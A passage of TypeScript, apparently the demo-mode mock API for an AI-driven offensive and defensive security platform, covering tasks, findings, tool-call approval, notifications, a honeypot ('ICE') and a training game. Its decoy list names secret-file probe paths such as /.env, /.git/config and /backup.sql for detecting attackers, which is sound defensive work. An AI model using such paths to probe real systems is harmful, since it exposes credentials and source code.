    const edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const e of edges) {
      for (const id of [e.src, e.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((n) => n.id === id);
        if (node) refs[id] = node;
      }
    }
    // ついでに、このページのノード (隣接ノードを含む) に紐づく資産も付け、展開時に表示できるようにする。
    const assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && seg.length === 2) {
    const since = Number(q.get("since") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 300));
    const items = mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (seg[0] === "exploration" && seg[1] === "activity" && seg.length === 3) {
    const a = mockActivity.find((x) => x.seq === Number(seg[2]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  // ── traffic / audit / settings ──
  if (path === "/audit") return D.audit;
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  if (path === "/traffic") return D.traffic;
  if (path === "/traffic/exchange") return D.trafficDetail;
  if (path === "/settings" && m === "GET") return D.settings;
  if (path === "/settings" && m === "PUT") return { ...D.settings, ...b };
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  // 隔離中のタスクでは、メインのエージェントとの会話も始められない（server/server.go:3853）。
  const chatTask = path === "/chat" && task ? mockTasks.find((item) => item.id === task) : undefined;
  if (chatTask?.quarantined) {
    throw new Error(mockQuarantineRefusal(chatTask));
  }
  if (path === "/chat")
    return {
      reply: "(demo) その提案を高優先度の意図として注入しました。work agent がまもなく実行します。",
      mode: "hint",
    };

  // ── ツール実行履歴 ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/test")
    return { ok: true, latency_ms: 128, model: String(b.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && m === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg[3] === "judgment" && seg.length === 4) {
    if (m === "POST") return runMockJudgment(seg[2], b.request_id);
    // 試験していないプロファイルは { run: null }（db/judgment.go:22）。
    return { run: structuredClone(mockJudgmentRuns[seg[2]] ?? null) };
  }
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview")
    return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "新しい対話";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "(demo) ツール実行出力の例です。", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && m === "POST") return { id: 3 };
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry (demo: 未設定) ──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length === 3) return { files: ["SKILL.md"] };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length >= 4)
    return { content: "# SKILL.md\n\n(demo) この skill の説明ファイルの例です。", file: seg.slice(3).join("/") };

  // ── AegisLoop の概要と攻防検証 ──
  // demo には防御側（調査・ログ接続・改善サイクル・防御計画）のデータがないので、その件数は 0 にする。
  // 画面は入れ子の値をそのまま読むため、下の読み取りフォールバックの {} では画面ごと落ちる。
  if (path === "/aegis/overview" && m === "GET")
    return {
      offensive: {
        tasks: mockTasks.length,
        active_tasks: mockTasks.filter((task) => task.status === "running" && !task.paused).length,
        findings: mockFindings.length,
        assets: mockAssets.length,
      },
      defensive: { cases: 0, active_runs: 0, sources: 0, observed_events: 0 },
      closed_loop: { cycles: 0 },
      generated_at: new Date().toISOString(),
    };
  // 一覧を包むオブジェクトで返す API。パスが s で終わるので、下の読み取りフォールバックに任せると [] になり、
  // 画面が .iterations などを読めない。demo には防御側のデータがないので、どれも空で返す。
  if (path === "/closed-loop/iterations" && m === "GET") return { iterations: [] };
  if (path === "/closed-loop/live-cycles" && m === "GET") return { cycles: [] };
  if (path === "/defensive/cases" && m === "GET") return { cases: [], total: 0 };
  if (seg[0] === "defensive" && seg[1] === "cases" && seg[3] === "runs" && seg.length === 4 && m === "GET")
    return { runs: [] };
  // 評価と保存は、サーバーがログを解析した結果を返す。下の書き込みのフォールバックの { ok: true } を
  // 結果として読むと、画面が落ちる。demo では評価も保存もしないので、画面が出せるエラーで返す。
  if (
    m === "POST" &&
    ([
      "/closed-loop/suggest",
      "/closed-loop/evaluate",
      "/closed-loop/iterations",
      "/closed-loop/live-cycles",
      "/defensive/cases",
      "/defensive/cases/preview",
    ].includes(path) ||
      (seg[0] === "defensive" && seg[1] === "cases" && seg[3] === "runs" && seg.length === 4) ||
      (seg[0] === "exploration" &&
        seg[1] === "findings" &&
        seg[3] === "defense" &&
        (seg[4] === "validations" || seg[4] === "replays") &&
        seg.length === 5))
  )
    throw new Error("デモモードでは、ログの評価と保存に対応していません");
  if (path === "/purple/overview" && m === "GET") {
    // demo の脆弱性には防御計画も検証の記録もないので、どれも「計画なし」で並べる。
    const page = Math.max(1, Number(q.get("page")) || 1);
    const limit = Math.min(100, Math.max(1, Number(q.get("limit")) || 20));
    const newestFirst = [...mockFindings].sort((x, y) => y.ts.localeCompare(x.ts));
    return {
      stats: {
        total_findings: mockFindings.length,
        planned: 0,
        validated: 0,
        needs_revalidation: 0,
        detected: 0,
        missed: 0,
        blocked: 0,
        replayed: 0,
        replay_passed: 0,
        replay_needs_revalidation: 0,
        execution_total: 0,
        execution_detected: 0,
        execution_missed: 0,
        execution_blocked: 0,
        execution_inconclusive: 0,
      },
      items: newestFirst.slice((page - 1) * limit, page * limit).map((finding) => ({
        finding_id: finding.id,
        name: finding.name ?? "",
        vulnclass: finding.vulnclass,
        severity: finding.severity,
        finding_status: finding.status,
        state: "unplanned",
        plan_revision: 0,
        detection: "not_tested",
        prevention: "not_tested",
        updated_at: finding.ts,
        replay_state: "none",
        replay_verdict: "",
        execution_state: "none",
      })),
      total: mockFindings.length,
      page,
      limit,
    };
  }

  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "defense" && seg.length === 4 && m === "GET")
    return { source_fingerprint: "", plan: null, evidence_version: 0, validations: [], state: "unplanned" };
  if (
    seg[0] === "exploration" &&
    seg[1] === "findings" &&
    seg[3] === "defense" &&
    seg[4] === "replays" &&
    seg.length === 5 &&
    m === "GET"
  )
    return { runs: [] };

  // ── notify ──
  // チャネルの種類は notify パッケージの登録内容と同じ。
  if (path === "/notify/meta" && m === "GET") {
    const channelsOn = mockNotifyChannels.filter((c) => c.enabled).length;
    const pending = mockNotifyDeliveries.filter((d) => d.state === "pending" || d.state === "sending").length;
    const failed = mockNotifyDeliveries.filter((d) => d.state === "failed").length;
    const sentToday = mockNotifyDeliveries.filter((d) => d.state === "sent").length;
    return {
      kinds: MOCK_NOTIFY_KINDS,
      enabled: true,
      public_base_url: "",
      digest_interval_min: "",
      defaults: { digest_interval_min: 30 },
      stats: {
        channels: mockNotifyChannels.length,
        channels_on: channelsOn,
        pending,
        failed,
        sent_today: sentToday,
        backlog_age_ms: 0,
      },
    };
  }
  if (path === "/notify/channels" && m === "GET") {
    return { channels: mockNotifyChannels.map((c) => structuredClone(c)) };
  }
  if (path === "/notify/channels" && m === "POST") {
    const kind = String(b.kind ?? "dingtalk");
    const kindMeta = MOCK_NOTIFY_KINDS.find((k) => k.kind === kind);
    const now = new Date().toISOString();
    const id = nextMockNotifyChannelId++;
    mockNotifyChannels.push({
      id,
      name: String(b.name ?? "").trim() || `チャンネル #${id}`,
      kind,
      enabled: b.enabled !== false,
      mode: b.mode === "digest" ? "digest" : "realtime",
      config: b.config && typeof b.config === "object" ? { ...(b.config as Record<string, unknown>) } : {},
      filter: b.filter && typeof b.filter === "object" ? { ...(b.filter as NotificationFilter) } : {},
      rate_per_min: typeof b.rate_per_min === "number" ? b.rate_per_min : (kindMeta?.default_rate_per_min ?? 0),
      created_at: now,
      updated_at: now,
      secret_keys: kindMeta?.secret_keys ?? [],
    });
    return { id };
  }
  if (seg[0] === "notify" && seg[1] === "channels" && seg.length === 3 && m === "PATCH") {
    const id = Number(seg[2]);
    const ch = mockNotifyChannels.find((c) => c.id === id);
    if (!ch) throw new Error("通知チャンネルが見つかりません");
    if (typeof b.name === "string" && b.name.trim()) ch.name = b.name.trim();
    if (typeof b.enabled === "boolean") ch.enabled = b.enabled;
    if (b.mode === "realtime" || b.mode === "digest") ch.mode = b.mode;
    if (typeof b.rate_per_min === "number") ch.rate_per_min = b.rate_per_min;
    if (b.config && typeof b.config === "object") ch.config = { ...(b.config as Record<string, unknown>) };
    if (b.filter && typeof b.filter === "object") ch.filter = { ...(b.filter as NotificationFilter) };
    ch.updated_at = new Date().toISOString();
    return { id };
  }
  if (seg[0] === "notify" && seg[1] === "channels" && seg.length === 3 && m === "DELETE") {
    const id = Number(seg[2]);
    const idx = mockNotifyChannels.findIndex((c) => c.id === id);
    if (idx < 0) throw new Error("通知チャンネルが見つかりません");
    mockNotifyChannels.splice(idx, 1);
    return { ok: true };
  }
  if (seg[0] === "notify" && seg[1] === "channels" && seg[3] === "test" && m === "POST") {
    return { ok: true, latency_ms: 42 };
  }
  if (path === "/notify/deliveries" && m === "GET") {
    const chID = Number(q.get("channel_id") || 0);
    const state = q.get("state") || "";
    const eventKind = q.get("event_kind") || "";
    const page = Math.max(1, Number(q.get("page")) || 1);
    const pageSize = Math.min(200, Math.max(1, Number(q.get("page_size")) || 50));
    const filtered = mockNotifyDeliveries.filter(
      (d) =>
        (!chID || d.channel_id === chID) && (!state || d.state === state) && (!eventKind || d.event_kind === eventKind),
    );
    const offset = (page - 1) * pageSize;
    return {
      deliveries: filtered.slice(offset, offset + pageSize).map((d) => structuredClone(d)),
      total: filtered.length,
      page,
      page_size: pageSize,
    };
  }
  if (seg[0] === "notify" && seg[1] === "deliveries" && seg[3] === "retry" && m === "POST") {
    const id = Number(seg[2]);
    const dl = mockNotifyDeliveries.find((d) => d.id === id);
    if (!dl || (dl.state !== "failed" && dl.state !== "skipped")) {
      throw new Error(`配信 ${id} が見つからないか、現在の状態では再送できません`);
    }
    dl.state = "pending";
    dl.attempts = 0;
    dl.last_error = "";
    return { ok: true };
  }

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: D.interceptRules };
  // demo には確かめた所有がない。空の一覧で返し、所有の確認の画面が空の表示を出せるようにする。
  if (path === "/target-ownership" && m === "GET") return [];
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle")
    return { ok: true, enabled: b.enabled ?? true };
  if (path === "/intercept/pending" && m === "GET")
    return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending")
      throw new Error("すでに処理されたか、存在しない承認です。記録を再読み込みしてください");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("正しくない承認操作です");
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = b.decision === "allowed" ? "人が実行を許可しました" : "人が実行を拒否しました";
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "デモモードではツールを実行しません。" : "";
    }
    return { ok: true };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("承認記録が見つかりません");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET")
    return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status))
      throw new Error("正しくない承認状態です");
    if (decisionSource && !["model", "rule", "policy", "unknown"].includes(decisionSource))
      throw new Error("正しくない判定の出典です");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[模型]") ? "model" : "unknown");
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource)
      );
    });
    if (!q.has("page") && !q.has("size") && !status && !decisionSource)
      return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };

  // ── ちょっと質問 (/btw): demo には脇のセッションがない ──
  // 明示的に当てる必要がある。パスが s で終わると、下の読み取りフォールバックが集合とみなして [] を返し、items が undefined になる。
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("デモモードではちょっと質問に対応していません");
  }

  // ── Liminwall ICE (RFC 0009): デモ用の状態付きモック ──
  if (seg[0] === "ice") {
    return handleMockICE(seg, m, b);
  }

  // ── LIMINWALL // CONTAINMENT OPS (RFC 0011): デモ用の隔離シミュレーションモック ──
  if (seg[0] === "game") {
    return handleMockGame(seg, m, b);
  }

  // ── 書き込みのフォールバック: 成功するが保存しない ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── 読み取りのフォールバック: 集合らしきものは []、それ以外は {} ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}

// ── Liminwall ICE (RFC 0009) デモ用ステート ──────────────────────────────────────
const mockICEDecoys: ICEDecoySpec[] = [
  {
    path: "/.env",
    prefix: false,
    kind: "env",
    content_type: "text/plain; charset=utf-8",
    description: "環境変数ファイル探索を検知する囮ルート",
  },
  {
    path: "/.git/config",
    prefix: false,
    kind: "git",
    content_type: "text/plain; charset=utf-8",
    description: "Git 設定ファイル探索を検知する囮ルート",
  },
  {
    path: "/backup.sql",
    prefix: false,
    kind: "sql",
    content_type: "text/plain; charset=utf-8",
    description: "SQL ダンプ探索を検知する囮ルート",
  },
  {
    path: "/api/ice/bypass",
    prefix: false,
    kind: "bypass",
    content_type: "application/json",
    description: "ICE バイパス試行を検知して RED ICE 隔離する囮ルート",
  },
  {
    path: "/api/internal/vault/",
    prefix: true,
    kind: "corridor",
    content_type: "application/json",
    description: "Liminal Endless Corridor（決定論的無限回廊）",
  },
];

let mockICELockdown: ICELockdownInfo = { active: false };
const mockICERevoked: ICERevokedSession[] = [];
const mockICELiminal: ICELiminalStats = {
  decoy_hits: 3,
  canary_replays: 1,
  corridor_visits: 2,
  shadow_trapped: 1,
  tarpit_active: 0,
  tarpit_limit: 64,
};
const mockICEEvents: ICEEvent[] = [
  {
    seq: 1,
    time: "2026-12-06T00:00:00.000Z",
    level: 1,
    level_tag: "WHITE_ICE",
    action: "decoy_tripped",
    scope: "system",
    target: "198.51.100.42",
    reason: "decoy tripped (env): GET /.env",
    actor: "ice-liminal",
    prev_hash: "0000000000000000000000000000000000000000000000000000000000000000",
    hash: "a3f5c91e7b02d84f6019e4527bc83091a5d42f8c71e63b9a04c2d5e8f17a90b2",
  },
];
const mockICEEvidence: ICEEvidenceRecord[] = [];
let mockICECanarySeq = 1;

function mockICEStatusSnapshot(): ICEStatus {
  const latest = mockICEEvents.at(-1);
  const level = mockICELockdown.active ? 5 : (latest?.level ?? 0);
  const levelTag = mockICELockdown.active ? "ABSOLUTE_ICE" : (latest?.level_tag ?? "NORMAL");
  return {
    level,
    level_tag: levelTag,
    lockdown: { ...mockICELockdown },
    revoked_session_count: mockICERevoked.length,
    revoked_sessions: [...mockICERevoked],
    active_stream_count: 1,
    liminal: { ...mockICELiminal },
    chain_valid: true,
    recent_events: [...mockICEEvents],
    trusted_proxies_configured: false,
    trusted_proxy_count: 0,
    untrusted_proxy_headers_seen: 0,
    runner_configured: true,
    runner_resync_active: true,
    pq_evidence_configured: true,
    pq_evidence_suite: "MLKEM1024-P384",
    pq_evidence_source: "keydir",
    pq_evidence_required: true,
    evidence_count: mockICEEvidence.length,
    recent_evidence: mockICEEvidence.slice(0, 20),
  };
}

function appendMockICEEvent(
  level: number,
  levelTag: string,
  action: string,
  scope: string,
  target: string,
  reason: string,
  actor: string,
) {
  const prev = mockICEEvents.at(-1);
  const seq = (prev?.seq ?? 0) + 1;
  const hashHex = `${seq.toString(16).padStart(8, "0")}b4e19c70f32a6d85c019e4527bc83091a5d42f8c71e63b9a04c2d5e8`;
  mockICEEvents.push({
    seq,
    time: new Date().toISOString(),
    level,
    level_tag: levelTag,
    action,
    scope,
    target,
    reason,
    actor,
    prev_hash: prev?.hash ?? "0000000000000000000000000000000000000000000000000000000000000000",
    hash: hashHex,
  });
  return hashHex;
}

function handleMockICE(seg: string[], method: string, body?: unknown): unknown {
  const sub = seg[1] ?? "";
  if (sub === "status" && method === "GET") {
    return mockICEStatusSnapshot();
  }
  if (sub === "decoys" && method === "GET") {
    const nonce = (mockICECanarySeq++).toString(16).padStart(16, "0");
    return {
      decoys: mockICEDecoys,
      stats: { ...mockICELiminal },
      fresh_canary: `liminwall_canary_secrets_${nonce}_demo0000000000000000000000000000`,
    };
  }
  if (sub === "evidence" && method === "GET") {
    return {
      evidence_dir_configured: true,
      pq_pubkey_configured: true,
      pq_suite: "MLKEM1024-P384",
      pq_source: "keydir",
      pq_required: true,
      count: mockICEEvidence.length,
      records: [...mockICEEvidence],
    };
  }
  if (sub === "sessions" && seg[2] === "revoke" && method === "POST") {
    const req = (body && typeof body === "object" ? body : {}) as {
      jti?: string;
      current?: boolean;
      shadow?: boolean;
      reason?: string;
    };
    const jti = (req.jti ?? "").trim() || (req.current ? "demo-current-session-jti" : "");
    if (!jti) throw new Error("失効させるセッションの jti を指定してください");
    const reason = (req.reason ?? "").trim() || "revoked by RED ICE";
    const now = new Date();
    const exp = new Date(now.getTime() + 7 * 24 * 3600 * 1000);
    mockICERevoked.unshift({
      jti,
      reason,
      actor: "admin",
      revoked_at: now.toISOString(),
      expires_at: exp.toISOString(),
    });
    if (req.shadow) mockICELiminal.shadow_trapped += 1;
    appendMockICEEvent(3, "RED_ICE", "session_revoked", "session", jti, reason, "admin");
    return { ok: true, level: "RED_ICE", jti, shadow: Boolean(req.shadow), ejected_streams: 1 };
  }
  if (sub === "lockdown" && method === "POST") {
    const req = (body && typeof body === "object" ? body : {}) as { confirm?: string; reason?: string };
    if ((req.confirm ?? "").trim() !== "LOCKDOWN") {
      throw new Error('緊急封鎖を発動するには confirm に "LOCKDOWN" を指定してください');
    }
    const reason = (req.reason ?? "").trim() || "manual emergency lockdown";
    const hash = appendMockICEEvent(5, "ABSOLUTE_ICE", "system_lockdown", "system", "", reason, "admin");
    const ts = new Date().toISOString();
    mockICELockdown = { active: true, reason, actor: "admin", locked_at: ts, event_hash: hash };
    const filename = `${ts.replaceAll(/[:.]/g, "")}-absolute_ice.json.pq`;
    mockICEEvidence.unshift({
      filename,
      timestamp: ts,
      trigger: "ABSOLUTE_ICE",
      scope: "system",
      reason,
      sha256: hash,
      encrypted: true,
      pq_suite: "MLKEM1024-P384",
      size_bytes: 2048,
    });
    appendMockICEEvent(
      5,
      "ABSOLUTE_ICE",
      "evidence_preserved",
      "system",
      "",
      `file=${filename} encrypted=true`,
      "ice-evidence",
    );
    return mockICEStatusSnapshot();
  }
  if (sub === "recover" && method === "POST") {
    const req = (body && typeof body === "object" ? body : {}) as { confirm?: string; reason?: string };
    if ((req.confirm ?? "").trim() !== "RECOVER") {
      throw new Error('緊急封鎖を解除するには confirm に "RECOVER" を指定してください');
    }
    const reason = (req.reason ?? "").trim() || "administrator approved recovery";
    mockICELockdown = { active: false };
    appendMockICEEvent(0, "NORMAL", "system_recovered", "system", "", reason, "admin");
    return mockICEStatusSnapshot();
  }
  return {};
}

// ── LIMINWALL // CONTAINMENT OPS (RFC 0011) デモ用モック ──────────────────────────
const mockGameProgress: GameProgress = {
  unlocked_stages: ["stage-1"],
  unlocked_modules: [],
  best_scores: {},
  best_ranks: {},
  achievements: [],
  total_clears: 0,
  total_runs: 0,
  total_correct_judgments: 0,
  endless_best_wave: 0,
  endless_best_score: 0,
};
const mockGameRuns = new Map<number, GameRunState>();
const mockGameHistory: GameHistoryItem[] = [];
let mockGameNextRunId = 1;

function buildMockGameCatalog(): GameCatalogResponse {
  const unlocked = new Set(mockGameProgress.unlocked_stages);
  return {
    title: "LIMINWALL // CONTAINMENT OPS",
    simulation_only: true,
    stages: [
      {
        id: "stage-1",
        number: 1,
        title: "静かな侵入者",
        subtitle: "導入作戦 — CERT 調査・Canary・AegisLoop・RED ICE",
        briefing:
          "社内ゲートウェイ上で不審なセッションが秘密ルートを探っています。正常セッションを巻き込まず、証拠を封緘して排除してください（デモモード）。",
        max_turns: 8,
        difficulty_mult: 1.0,
        highlights: ["CERT 調査", "Canary 設置", "AegisLoop 評価", "RED ICE"],
        unlocked: unlocked.has("stage-1"),
        coming_soon: false,
        best_score: mockGameProgress.best_scores["stage-1"] ?? 0,
        best_rank: mockGameProgress.best_ranks["stage-1"] ?? "",
      },
      {
        id: "stage-2",
        number: 2,
        title: "鏡の廊下（Mirror Hall）",
        subtitle: "中級作戦 — Shadow Session 心理戦 × 2 体同時封じ込め",
        briefing: "2 つの侵害セッションを Mirror Hall と Canary で封じ込める作戦です。",
        max_turns: 9,
        difficulty_mult: 1.25,
        highlights: ["Mirror Hall 心理戦", "Suspicion 管理", "Canary 捕捉"],
        unlocked: unlocked.has("stage-2"),
        coming_soon: false,
        best_score: mockGameProgress.best_scores["stage-2"] ?? 0,
        best_rank: mockGameProgress.best_ranks["stage-2"] ?? "",
      },
      {
        id: "stage-3",
        number: 3,
        title: "汚染された相棒",
        subtitle: "上級作戦 — 毒入り共闘 AI 提案 × RED & BLACK ICE 複合戦",
        briefing: "汚染ルール提案を見抜き、RED ICE と BLACK ICE で完全封緘します。",
        max_turns: 10,
        difficulty_mult: 1.5,
        highlights: ["毒入り提案の見抜き", "RED + BLACK ICE 併用", "AegisLoop 精密評価"],
        unlocked: unlocked.has("stage-3"),
        coming_soon: false,
